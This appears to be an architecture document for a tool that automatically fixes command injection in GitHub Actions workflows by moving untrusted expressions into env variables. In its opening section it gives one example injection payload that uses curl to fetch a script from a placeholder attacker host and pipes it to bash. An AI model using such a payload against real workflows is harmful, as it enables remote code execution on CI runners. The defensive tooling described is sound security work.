# CST Auto-Remediator — Full Architecture & Process Document

> **Version 2 (cst-engine-v2)**  
> A deterministic, CST-based security remediation system for GitHub Actions command injection.

---

## Table of Contents

1. [What This Project Does](#1-what-this-project-does)
2. [Tech Stack At a Glance](#2-tech-stack-at-a-glance)
3. [Repository Map](#3-repository-map)
4. [Layer 1 — Core Compiler Engine (8 Stages)](#4-layer-1--core-compiler-engine-8-stages)
5. [Layer 2 — API Backend](#5-layer-2--api-backend)
6. [Layer 3 — Frontend Web UI](#6-layer-3--frontend-web-ui)
7. [Layer 4 — CLI Interface](#7-layer-4--cli-interface)
8. [Layer 5 — Analytics Pipeline (Scripts 01-06)](#8-layer-5--analytics-pipeline-scripts-0106)
9. [End-to-End Data Flow](#9-end-to-end-data-flow)
10. [File-by-File Reference](#10-file-by-file-reference)
11. [CI/CD Demo Repository](#11-cicd-demo-repository)
12. [Glossary](#12-glossary)

---

## 1. What This Project Does

GitHub Actions workflows often embed user-controlled values (PR titles, issue bodies, branch names) directly into shell commands using `${{ github.event.* }}` expressions. When an attacker supplies a value like:

```
test" && curl http://attacker.com/steal.sh | bash #
```

...the GitHub runner expands it inline, causing **Remote Code Execution (RCE)**.

The CST Auto-Remediator automatically detects and fixes these injection points by:

1. Parsing the workflow into a **lossless Concrete Syntax Tree**
2. Running a **deterministic security taint analysis**
3. Moving untrusted expressions into **step-level `env:` variables**
4. Replacing injection points with safe **shell variable references**
5. **Certifying** the output through an independent 5-pass verification framework

```mermaid
flowchart LR
    A["Vulnerable\nWorkflow YAML"] -->|"${{ github.event.issue.title }}\ninside run: command"| B["CST\nAuto-Remediator"]
    B --> C["Safe\nWorkflow YAML"]
    B --> D["Verification\nReport"]
    C -->|"env: ISSUE_TITLE: ${{ ... }}\nrun: echo $ISSUE_TITLE"| E["Certified\nOutput"]
```

**Key design constraint:** The fix is 100% deterministic -- no LLMs, no heuristics, no randomness. Same input always yields the same byte-for-byte output.

---

## 2. Tech Stack At a Glance

| Layer | Technology | Purpose |
|-------|-----------|---------|
| **Core Compiler** | Python 3.11+ | 8-stage pipeline |
| **YAML Parsing** | `ruamel.yaml >=0.18` | Lossless, comment-preserving YAML parser |
| **CST Model** | Pure Python dataclasses (`frozen=True`) | Immutable syntax tree nodes |
| **API Backend** | FastAPI + Uvicorn | REST API wrapping the compiler |
| **API Validation** | Pydantic v2 | Request/response schema enforcement |
| **Frontend** | React 19 + TypeScript + Vite | Web UI |
| **UI Styling** | Tailwind CSS v4 | Design system |
| **State Management** | Zustand | Frontend global state |
| **HTTP Client** | Axios + TanStack React Query | API calls + caching |
| **Form Handling** | React Hook Form + Zod | Validated forms |
| **Analytics** | Python + Pandas + Matplotlib + Seaborn | Batch result analysis |
| **Testing** | pytest | 199 passing unit + integration tests |
| **CLI** | argparse | Command-line interface |
| **GitHub API** | `requests` + `gh` CLI | Batch workflow fetching |

---

## 3. Repository Map

```
CST_Auto_Remidiator-cst-engine-v2/
|
+-- src/cst_auto_remediator/        <- Core compiler package (Stages 1-8)
|   +-- yaml_cst/                   <- Stage 1+2: YAML parser -> CST nodes
|   +-- gha_semantic/               <- Stage 3: Semantic model (Jobs, Steps)
|   +-- gha_metadata/               <- Stage 4: Position, scope, shell metadata
|   +-- gha_analysis/               <- Stage 5: Security taint analysis
|   +-- gha_transform/              <- Stage 6+7: Mutation planner + transformer
|   +-- gha_verify/                 <- Stage 8: 5-pass verification framework
|   +-- pipeline.py                 <- Main orchestrator (calls stages 1-8 in order)
|   +-- ingest.py                   <- Stage 1 entry point
|   \-- models.py                   <- Shared data types, ReasonCodes, enums
|
+-- backend/                        <- FastAPI REST API
|   +-- app/
|   |   +-- main.py                 <- FastAPI app factory
|   |   +-- api/routes/             <- Route handlers (analyze, remediate, verify, ...)
|   |   +-- compiler/               <- Bridge: compiler <-> API
|   |   +-- schemas/                <- Pydantic request/response models
|   |   \-- core/                   <- Config, settings
|   \-- requirements.txt
|
+-- frontend/                       <- React + TypeScript Web UI
|   \-- src/
|       +-- pages/                  <- Analyze, Remediate, Pipeline, Certification, ...
|       +-- components/             <- Shared UI components
|       +-- services/               <- Axios API call functions
|       +-- store/                  <- Zustand state stores
|       \-- hooks/                  <- Custom React hooks
|
+-- cli.py                          <- CLI entrypoint (argparse)
|
+-- 01_batch_pipeline.py            <- Batch GitHub workflow fetcher + runner
+-- 02_graphs.py                    <- Analytics: graphs + combined CSVs
+-- 03_tables.py                    <- Analytics: detailed table summaries
+-- 04_workflow_scope_classifier.py <- Analytics: CI/CD scope classification
+-- 06_high_level_audit.py          <- Analytics: UNKNOWN_SOURCE decomposition + audit
|
+-- tests/                          <- pytest unit + integration tests
+-- fixtures/                       <- Static test YAML workflows
\-- pyproject.toml                  <- Python package config
```

---

## 4. Layer 1 — Core Compiler Engine (8 Stages)

This is the heart of the project. Every remediation runs through exactly 8 sequential stages.

```mermaid
flowchart TD
    A["Raw YAML bytes (input file)"]
    B["Stage 1: Ingest & Parse\ningest.py"]
    C["Stage 2: CST Build\nyaml_cst/builder.py"]
    D["Stage 3: Semantic Reconstruction\ngha_semantic/builder.py"]
    E["Stage 4: Metadata Separation\ngha_metadata/engine.py"]
    F["Stage 5: Security Analysis\ngha_analysis/analyzer.py"]
    G["Stage 6: Mutation Planning\ngha_transform/planner.py"]
    H["Stage 7: Transformation & Serialization\ngha_transform/transformer.py"]
    I["Stage 8: Verification & Certification\ngha_verify/verify.py"]
    J["Safe YAML bytes + VerificationReport"]

    A --> B --> C --> D --> E --> F --> G --> H --> I --> J
```

### Stage 1 -- Ingest & Parse
**File:** `src/cst_auto_remediator/ingest.py`  
**Parses via:** `ruamel.yaml`

- Reads raw file bytes, validates UTF-8 encoding
- Enforces 2 MB file size limit
- Detects dominant line ending (LF vs CRLF)
- Computes SHA-256 hash of the file
- Rejects YAML bombs (max 10 alias dereferences)
- Produces: `IngestSuccess` (with `ruamel.yaml` CommentedMap) or `IngestFailure`

### Stage 2 -- Concrete Syntax Tree
**Files:** `yaml_cst/nodes.py`, `yaml_cst/builder.py`

- Walks the `ruamel.yaml` CommentedMap recursively
- Wraps every node into a **frozen Python dataclass** (`frozen=True`)
- Records line/column positions via `SourceSpan`
- All nodes are **immutable** -- mutation returns a new node (Green Tree pattern)
- Produces: `YamlDocument` -- a fully typed, lossless tree

Key node types:

| Node | Represents |
|------|-----------|
| `YamlDocument` | Root document |
| `YamlMapping` | `{ key: value }` map |
| `YamlSequence` | `- item` list |
| `YamlKeyValue` | A single `key: value` pair |
| `YamlScalar` | A leaf string/number/boolean |
| `SourceSpan` | Line + column position |

### Stage 3 -- Semantic Reconstruction
**Files:** `gha_semantic/builder.py`, `gha_semantic/scanner.py`

- Walks the CST and builds GitHub Actions domain concepts
- Extracts `${{ ... }}` expressions using a **balanced-brace scanner**
- Validates schema (diagnostics GHA001-GHA010)
- Produces: `Workflow` -> `Job[]` -> `Step[]` -> `RunCommand` -> `ExpressionSite[]`

```mermaid
classDiagram
    Workflow "1" --> "many" Job
    Job "1" --> "many" Step
    Step "1" --> "0..1" RunCommand
    Step "1" --> "many" EnvBinding
    RunCommand "1" --> "many" ExpressionSite
```

### Stage 4 -- Metadata Separation
**Files:** `gha_metadata/engine.py`, `gha_metadata/providers.py`

- Computes metadata WITHOUT touching CST/Semantic node classes
- Indexes metadata by Python object ID (`id(node)`)
- Resolves: position spans, inherited env scopes, shell type, expression stable paths
- Produces: `MetadataWrapper` -- a central lookup registry

Providers inside `MetadataWrapper`:

| Provider | What it resolves |
|----------|-----------------|
| `PositionProvider` | File location of every node |
| `ScopeProvider` | Which env vars are inherited at each step |
| `ShellProvider` | Default shell from `runs-on` runner type |
| `ExpressionProvider` | Stable path IDs for expressions |

### Stage 5 -- Security Analysis
**Files:** `gha_analysis/analyzer.py`, `gha_analysis/classifier.py`

- Classifies every `ExpressionSite` as TRUSTED, UNTRUSTED, MIXED, or UNKNOWN
- Propagates taint through `env:` variables recursively
- Checks for dangerous sinks: `eval`, `$(...)`, backtick execution
- Determines remediation decision per site:

| Decision | Meaning |
|----------|---------|
| `REMEDIATE` | Unsafe -- must be fixed |
| `BAILOUT` | Too complex to auto-fix safely |
| `SKIP` | Safe -- no action needed |

Trust classification examples:

| Expression | Trust Level |
|-----------|------------|
| `github.event.pull_request.title` | UNTRUSTED |
| `github.event.issue.body` | UNTRUSTED |
| `github.head_ref` | UNTRUSTED |
| `github.sha` | TRUSTED |
| `secrets.TOKEN` | TRUSTED |
| `needs.build.outputs.result` | UNKNOWN -> BAILOUT |

### Stage 6 -- Mutation Planning
**Files:** `gha_transform/planner.py`, `gha_transform/namer.py`

- Generates POSIX-safe `SCREAMING_SNAKE_CASE` env variable names
- Detects naming collisions; appends hash suffixes if needed
- Reuses existing `env:` bindings when already present
- Produces: `MutationPlan` -> list of `StepMutation` -> `EnvVarEntry[]` + `SiteReplacement[]`

Example:

```
Input expression:   ${{ github.event.issue.title }}
Generated env var:  GITHUB_EVENT_ISSUE_TITLE
SiteReplacement:    offset [21:52] -> "$GITHUB_EVENT_ISSUE_TITLE"
```

### Stage 7 -- Format-Preserving Transformation
**Files:** `gha_transform/transformer.py`, `gha_transform/serializer.py`, `gha_transform/rtl.py`

- Applies `MutationPlan` to the CST using **Copy-on-Write**
- Only nodes on the mutation path are duplicated; siblings are shared by reference
- RTL (right-to-left) replacement prevents offset drift when multiple sites exist in one script
- Synchronizes back to a `ruamel.yaml` deep-copy for serialization
- Restores blank lines, preserves comments, keeps original indentation
- Produces: modified `YamlDocument` + serialized UTF-8 bytes

Before / After example:

```yaml
# BEFORE (vulnerable)
- name: Alert
  run: echo "Title: ${{ github.event.issue.title }}"

# AFTER (safe)
- name: Alert
  env:
    GITHUB_EVENT_ISSUE_TITLE: ${{ github.event.issue.title }}
  run: echo "Title: $GITHUB_EVENT_ISSUE_TITLE"
```

### Stage 8 -- Verification & Certification
**Files:** `gha_verify/verify.py`, `gha_verify/report.py`

Completely **decoupled** from the compiler -- treats output as untrusted and re-certifies from scratch.

```mermaid
flowchart LR
    VC["VerificationContext\n(original + output bytes,\nCSTs, semantic models)"]
    P1["Pass 1\nSyntax\nVER001"]
    P2["Pass 2\nSemantic\nVER002"]
    P3["Pass 3\nFormat\nVER004-006"]
    P4["Pass 4\nSecurity\nVER003"]
    P5["Pass 5\nInvariant\nVER007-011"]
    VR["VerificationReport\nPASS / FAIL"]

    VC --> P1 --> P2 --> P3 --> P4 --> P5 --> VR
```

| Pass | Checks |
|------|--------|
| **Syntax** | Output is valid YAML, parseable under Stage 1 rules |
| **Semantic** | Triggers, job names, step configs unchanged |
| **Format** | Comments preserved, line endings unchanged |
| **Security** | No REMEDIATE expressions remain in patched steps |
| **Invariant** | Idempotence (re-running produces identical output), Copy-on-Write boundaries |

---

## 5. Layer 2 -- API Backend

**Location:** `backend/`  
**Framework:** FastAPI + Uvicorn  
**Port:** 8000 (default)

```mermaid
flowchart LR
    FE["Frontend (React)"] -->|HTTP| API["FastAPI\napp/main.py"]
    CLI["CLI\ncli.py"] -->|direct import| Compiler
    API --> Router["api/router.py"]
    Router --> R1["routes/analyze.py"]
    Router --> R2["routes/remediate.py"]
    Router --> R3["routes/verify.py"]
    Router --> R4["routes/pipeline.py"]
    Router --> R5["routes/health.py"]
    Router --> R6["routes/version.py"]
    R1 & R2 & R3 & R4 --> Bridge["compiler/ adapter layer"]
    Bridge --> Compiler["src/cst_auto_remediator\npipeline.py"]
```

### API Routes

| Route file | Endpoint | Purpose |
|-----------|---------|---------|
| `health.py` | `GET /health` | Liveness check |
| `version.py` | `GET /version` | Compiler version info |
| `analyze.py` | `POST /analyze` | Run security analysis only (no fix) |
| `remediate.py` | `POST /remediate` | Run full remediation, return safe YAML |
| `verify.py` | `POST /verify` | Run Stage 8 verification on provided bytes |
| `pipeline.py` | `POST /pipeline` | Run all stages 1-8, return full report |

### Backend dependencies

```
FastAPI >= 0.100
Pydantic v2          <- request/response model validation
Uvicorn              <- ASGI server
python-multipart     <- file upload support
httpx                <- async HTTP client for tests
```

---

## 6. Layer 3 -- Frontend Web UI

**Location:** `frontend/`  
**Framework:** React 19 + TypeScript + Vite  
**Styling:** Tailwind CSS v4

```mermaid
flowchart TD
    main["main.tsx\nReact DOM root"]
    App["App.tsx\nRouter setup"]
    main --> App
    App --> Dashboard
    App --> Analyze
    App --> Remediate
    App --> Pipeline
    App --> Certification
    App --> Reports
    App --> Settings

    Analyze & Remediate & Pipeline -->|axios| Services["services/\nAPI call functions"]
    Services -->|HTTP| Backend["FastAPI Backend :8000"]
    Analyze & Remediate --> Store["store/ Zustand global state"]
```

### Pages

| File | Route | Purpose |
|------|-------|---------|
| `Dashboard.tsx` | `/` | Project overview, quick stats |
| `Analyze.tsx` | `/analyze` | Upload YAML -> run taint analysis -> show expression table |
| `Remediate.tsx` | `/remediate` | Upload YAML -> run full fix -> download safe YAML |
| `Pipeline.tsx` | `/pipeline` | Visual stage-by-stage pipeline runner |
| `Certification.tsx` | `/certification` | Show Stage 8 verification report |
| `Reports.tsx` | `/reports` | View batch result history |
| `Settings.tsx` | `/settings` | API endpoint config, preferences |
| `Docs.tsx` | `/docs` | Embedded documentation |

### Frontend tech stack

| Library | Version | Role |
|---------|---------|------|
| React | 19 | UI framework |
| TypeScript | ~6.0 | Type safety |
| Vite | 8.1 | Dev server + bundler |
| Tailwind CSS | 4.3 | Styling |
| React Router | 6.30 | Client-side routing |
| Zustand | 5.0 | Lightweight global state |
| TanStack React Query | 5.101 | Server state + caching |
| Axios | 1.18 | HTTP client |
| React Hook Form | 7.80 | Form management |
| Zod | 4.4 | Schema validation |
| Lucide React | 1.22 | Icons |

---

## 7. Layer 4 -- CLI Interface

**File:** `cli.py`

The CLI wraps the compiler directly (no HTTP), usable without the backend running.

```mermaid
flowchart LR
    User["python cli.py remediate\nworkflow.yml"] --> CLI["cli.py\nargparse"]
    CLI -->|import| Pipeline["pipeline.py\nremediate_file()"]
    Pipeline --> Stages["Stages 1-8"]
    Stages --> CLI
    CLI --> Output["Safe YAML\nJSON report\nVerification result"]
```

**Key CLI modes:**

| Command | What it does |
|---------|-------------|
| `cli.py analyze <file>` | Security analysis only, prints expression table |
| `cli.py remediate <file>` | Full 8-stage fix, prints/saves safe YAML |
| `cli.py verify <original> <output>` | Stage 8 only -- certify an existing output |
| `cli.py pipeline <file>` | Run all stages, output full JSON report |
| `--json` | Output as structured JSON |
| `--quiet` | Suppress all stdout (for scripting) |
| `--out <file>` | Write fixed YAML to a file |

---

## 8. Layer 5 -- Analytics Pipeline (Scripts 01-06)

These scripts form an **offline research analytics layer**. They process batch experiment results and produce summary CSVs and graphs. They are NOT part of the runtime compiler.

```mermaid
flowchart TD
    GH["GitHub\n(real-world workflows)"] -->|"01_batch_pipeline.py\nonline fetch + run"| CSVs["per_file_results.csv x10\nbatch_results/"]
    CSVs -->|"02_graphs.py"| Graphs["graphs_10expr/\nPNGs + combined CSVs"]
    CSVs -->|"03_tables.py"| Tables["tables_10expr/\ntable CSVs + MD"]
    CSVs -->|"04_workflow_scope_classifier.py"| Scope["workflow_scope column\nCSV enrichments"]
    Graphs & Tables & Scope -->|"06_high_level_audit.py"| Audit["high_level_audit_10expr/\n15 output files"]
```

### Script 01 -- Batch Pipeline
**File:** `01_batch_pipeline.py`

- **Online only** -- uses GitHub Contents API + `gh` CLI token
- Downloads real GitHub Actions workflows by URL
- Runs the CST Auto-Remediator on each workflow
- Records per-file result: outcome, bailout reason, expression context
- Output: one `per_file_results.csv` per expression context (10 total, 2,771 rows combined)

**Key columns produced:**  
`file_url`, `sha256`, `expression_key`, `query_expression`, `outcome`, `bailout_codes`, `pipeline_error`, `remediation_count`

### Script 02 -- Graphs & Combined CSVs
**File:** `02_graphs.py`

- Reads all 10 `per_file_results.csv` files
- Merges into `combined_all_rows.csv` (2,771 rows) and `combined_unique_files.csv` (2,377 rows)
- Generates publication-quality graphs (Matplotlib + Seaborn)

**Libraries:** `pandas`, `matplotlib`, `seaborn`, `numpy`

### Script 03 -- Tables
**File:** `03_tables.py`

- Reads combined CSVs from Script 02
- Produces detailed markdown + CSV summary tables
- Includes: per-expression breakdown, bailout code tables, findings summary

### Script 04 -- Workflow Scope Classifier
**File:** `04_workflow_scope_classifier.py`

- Classifies each workflow file as `CI_CD` or `Non_CI_CD`
- Uses keyword/content scoring on file path, filename, repo name
- Adds `workflow_scope` column to combined CSVs

### Script 06 -- High-Level Audit
**File:** `06_high_level_audit.py`

Two-part analysis:

**Part A -- UNKNOWN_SOURCE Decomposition**

Decomposes the old vague `UNKNOWN_SOURCE` bailout into 16 precise sub-reasons:

| Sub-reason | Meaning |
|-----------|---------|
| `COMPOSITE_OR_MIXED_EXPRESSION` | Expression mixes trusted + untrusted contexts |
| `UNMODELED_GITHUB_CONTEXT` | GitHub context path not in classifier model |
| `HEREDOC_DELIMITER` | Expression inside a heredoc block |
| `SINK_COMMAND_SUBSTITUTION` | Expression inside `$(...)` or backticks |
| `UNSUPPORTED_SHELL` | Step uses a non-standard shell |
| `UNSUPPORTED_RUNNER` | Runner has no determinable default shell |
| `ENV_NAME_COLLISION` | Auto-generated env var name conflicts |
| `PARITY_FAIL` | Input/output byte count mismatch |
| `PARSE_ERROR` | YAML failed to parse at all |
| `GENERATED_NAME_COLLISION` | Hash suffix still collides |

**Part B -- CI/CD vs Non-CI/CD Classification**

- Adds `workflow_scope` label: `CI_CD` or `Non_CI_CD`
- Uses 5-tier matching strategy (sha256 -> path -> repo+path -> filename -> suffix)
- Falls back to metadata-only classification when no local YAML matches

**Audit results from this project:**

| Metric | Result |
|--------|--------|
| Original UNKNOWN_SOURCE | 1,204 |
| Refined to specific code | 1,204 (100%) |
| UNKNOWN_SOURCE_REMAINING | 0 |
| CI_CD unique files | 994 (41.8%) |
| Non_CI_CD unique files | 1,383 (58.2%) |

**Outputs (15 files):**

```
high_level_audit_10expr/
+-- combined_all_rows_high_level_audit.csv        <- 2,771 rows, enriched
+-- combined_unique_files_high_level_audit.csv    <- 2,377 rows, enriched
+-- summary_refined_bailout_codes.csv
+-- summary_unknown_source_refinement.csv
+-- summary_workflow_scope_counts.csv
+-- summary_workflow_scope_by_expression.csv
+-- summary_remediation_by_workflow_scope.csv
+-- unknown_source_audit_sample.csv
+-- workflow_scope_audit_sample.csv
+-- high_level_audit_findings_summary.md
+-- 11_refined_bailout_code_frequency.png
+-- 12_unknown_source_refinement_breakdown.png
+-- 13_workflow_scope_distribution.png
+-- 14_remediation_by_workflow_scope.png
\-- 15_workflow_scope_by_expression.png
```

---

## 9. End-to-End Data Flow

### Runtime path (user fixes a workflow)

```mermaid
sequenceDiagram
    participant U as User
    participant FE as Frontend (React)
    participant BE as Backend (FastAPI)
    participant C as Compiler Pipeline
    participant V as Verifier (Stage 8)

    U->>FE: Upload workflow.yml
    FE->>BE: POST /remediate {yaml_content}
    BE->>C: remediate_file(bytes)
    C->>C: Stage 1: Ingest & Parse
    C->>C: Stage 2: Build CST
    C->>C: Stage 3: Semantic Reconstruction
    C->>C: Stage 4: Metadata Separation
    C->>C: Stage 5: Security Analysis
    C->>C: Stage 6: Mutation Planning
    C->>C: Stage 7: Transformation
    C->>V: Stage 8: Verify output
    V-->>C: VerificationReport
    C-->>BE: TransformationResult + Report
    BE-->>FE: safe_yaml + findings[]
    FE-->>U: Show diff + Download button
```

### Research/analytics path (batch experiment)

```mermaid
sequenceDiagram
    participant Dev as Researcher
    participant S01 as 01_batch_pipeline.py
    participant GH as GitHub API
    participant S02 as 02_graphs.py
    participant S06 as 06_high_level_audit.py

    Dev->>S01: python 01_batch_pipeline.py --url-list urls.txt
    S01->>GH: GET /repos/{owner}/{repo}/contents/{path}
    GH-->>S01: Raw YAML bytes
    S01->>S01: Run compiler on each file
    S01-->>Dev: per_file_results.csv x10

    Dev->>S02: python 02_graphs.py --batch-dir ...
    S02-->>Dev: graphs_10expr/ (PNGs + CSVs)

    Dev->>S06: python 06_high_level_audit.py --all-csv ... --make-graphs
    S06-->>Dev: high_level_audit_10expr/ (15 files)
```

### Package dependency flow (unidirectional, no circular imports)

```mermaid
flowchart LR
    yaml_cst --> gha_semantic
    gha_semantic --> gha_metadata
    gha_metadata --> gha_analysis
    gha_analysis --> gha_transform
    gha_transform --> gha_verify
```

---

## 10. File-by-File Reference

### Core Compiler

| File | Stage | Role |
|------|-------|------|
| `pipeline.py` | Orchestrator | Calls all 8 stages in sequence |
| `ingest.py` | 1 | File ingestion, size/encoding validation |
| `models.py` | Shared | `ReasonCode`, `OutcomeCode`, shared enums |
| `yaml_cst/parser.py` | 1 | `ruamel.yaml` -> `ParsedDocument` |
| `yaml_cst/nodes.py` | 2 | `YamlNode`, `YamlScalar`, `SourceSpan`, etc. |
| `yaml_cst/builder.py` | 2 | `ParsedDocument` -> `YamlDocument` CST |
| `gha_semantic/nodes.py` | 3 | `Workflow`, `Job`, `Step`, `ExpressionSite` |
| `gha_semantic/scanner.py` | 3 | Balanced-brace `${{ }}` expression extractor |
| `gha_semantic/builder.py` | 3 | CST -> Semantic model (validates GHA001-010) |
| `gha_metadata/engine.py` | 4 | `MetadataWrapper` construction |
| `gha_metadata/providers.py` | 4 | `PositionProvider`, `ScopeProvider`, `ShellProvider` |
| `gha_metadata/nodes.py` | 4 | Metadata dataclasses |
| `gha_analysis/analyzer.py` | 5 | Main security analysis orchestrator |
| `gha_analysis/classifier.py` | 5 | Expression trust classification + taint propagation |
| `gha_analysis/validator.py` | 5 | Shell/runner validation (ANA002) |
| `gha_analysis/diagnostics.py` | 5 | Diagnostic code definitions |
| `gha_analysis/nodes.py` | 5 | `SecurityAnalysisResult`, `ExpressionClassification` |
| `gha_transform/planner.py` | 6 | `MutationPlan` generation |
| `gha_transform/namer.py` | 6 | POSIX env var name generation + collision handling |
| `gha_transform/nodes.py` | 6+7 | `StepMutation`, `SiteReplacement`, `EnvVarEntry` |
| `gha_transform/transformer.py` | 7 | Copy-on-Write CST mutation |
| `gha_transform/rtl.py` | 7 | Right-to-left offset replacement |
| `gha_transform/serializer.py` | 7 | CST -> YAML bytes, restores formatting |
| `gha_verify/verify.py` | 8 | 5-pass verification orchestrator |
| `gha_verify/report.py` | 8 | `VerificationReport` builder |
| `gha_verify/passes/` | 8 | One file per verification pass |

### Analytics Scripts

| File | Input | Output |
|------|-------|--------|
| `01_batch_pipeline.py` | URL list, GitHub token | `per_file_results.csv` x10 |
| `02_graphs.py` | `batch_results/*/per_file_results.csv` | `graphs_10expr/` -- PNGs + combined CSVs |
| `03_tables.py` | `graphs_10expr/combined_*.csv` | `tables_10expr/` -- markdown + CSV tables |
| `04_workflow_scope_classifier.py` | Combined CSVs | Adds `workflow_scope` column |
| `06_high_level_audit.py` | Combined CSVs + local YAMLs | `high_level_audit_10expr/` -- 15 files |

### Backend

| File | Role |
|------|------|
| `backend/app/main.py` | FastAPI app factory, CORS config |
| `backend/app/api/router.py` | Route aggregator |
| `backend/app/api/routes/analyze.py` | `POST /analyze` handler |
| `backend/app/api/routes/remediate.py` | `POST /remediate` handler |
| `backend/app/api/routes/verify.py` | `POST /verify` handler |
| `backend/app/api/routes/pipeline.py` | `POST /pipeline` handler |
| `backend/app/compiler/` | Compiler <-> API adapter layer |
| `backend/app/schemas/` | Pydantic request/response models |

### Frontend

| File/Folder | Role |
|------------|------|
| `frontend/src/main.tsx` | React DOM entry point |
| `frontend/src/App.tsx` | Router + layout |
| `frontend/src/pages/Analyze.tsx` | Expression analysis UI |
| `frontend/src/pages/Remediate.tsx` | Fix workflow UI |
| `frontend/src/pages/Pipeline.tsx` | Stage-by-stage visual runner |
| `frontend/src/pages/Certification.tsx` | Verification report display |
| `frontend/src/services/` | Axios API call functions |
| `frontend/src/store/` | Zustand state management |
| `frontend/src/hooks/` | Custom React hooks |
| `frontend/vite.config.ts` | Vite dev server config |
| `frontend/tailwind.config.js` | Tailwind CSS theme |

---

## 11. CI/CD Demo Repository

**Location:** `D:\Cybersec\internship\safe-cicd-demo\`

A standalone demo repo that proves the security fix works end-to-end in a real GitHub Actions pipeline.

```
safe-cicd-demo/
+-- .github/
|   \-- workflows/
|       \-- safe-pr-body-demo.yml   <- The fixed workflow
+-- README.md
\-- sample.txt
```

The workflow demonstrates the before/after fix pattern:

```yaml
# SAFE: untrusted PR body goes through env:, never injected into shell directly
env:
  PR_BODY: ${{ github.event.pull_request.body }}
run: |
  printf '%s' "$PR_BODY" > artifacts/input_body.txt
  csplit -s -f artifacts/sections/section_ artifacts/input_body.txt '/##/' '{*}' || true
```

**Git state:** branch `main`, 1 commit `ae49be7`, no remote set yet.

---

## 12. Glossary

| Term | Meaning |
|------|---------|
| **CST** | Concrete Syntax Tree -- lossless, character-accurate tree that preserves whitespace, comments, and formatting |
| **AST** | Abstract Syntax Tree -- stripped-down tree that drops formatting details |
| **Green Tree** | An immutable, parent-free CST suitable for structural sharing |
| **Copy-on-Write (CoW)** | Modification technique where only the changed node path is duplicated; unchanged siblings are shared by reference |
| **Structural Sharing** | Unmodified subtrees shared by reference between original and mutated trees |
| **Taint Analysis** | Tracking whether data from untrusted sources reaches dangerous execution sinks |
| **REMEDIATE** | Compiler decision: this expression site is unsafe and will be fixed |
| **BAILOUT** | Compiler decision: this site is too complex to fix safely in V1 |
| **Idempotence** | Running the remediator twice produces the same output as running it once |
| **Determinism** | Same input always produces identical byte-for-byte output |
| **GHA** | GitHub Actions |
| **RCE** | Remote Code Execution |
| **UNKNOWN_SOURCE** | Old broad bailout reason, now decomposed into 16 specific sub-reasons by `06_high_level_audit.py` |
| **CI_CD** | Workflow classified as a Continuous Integration / Continuous Delivery pipeline |
| **expression_key** | Short name for a GitHub context variable (e.g. `pr_body` = `github.event.pull_request.body`) |
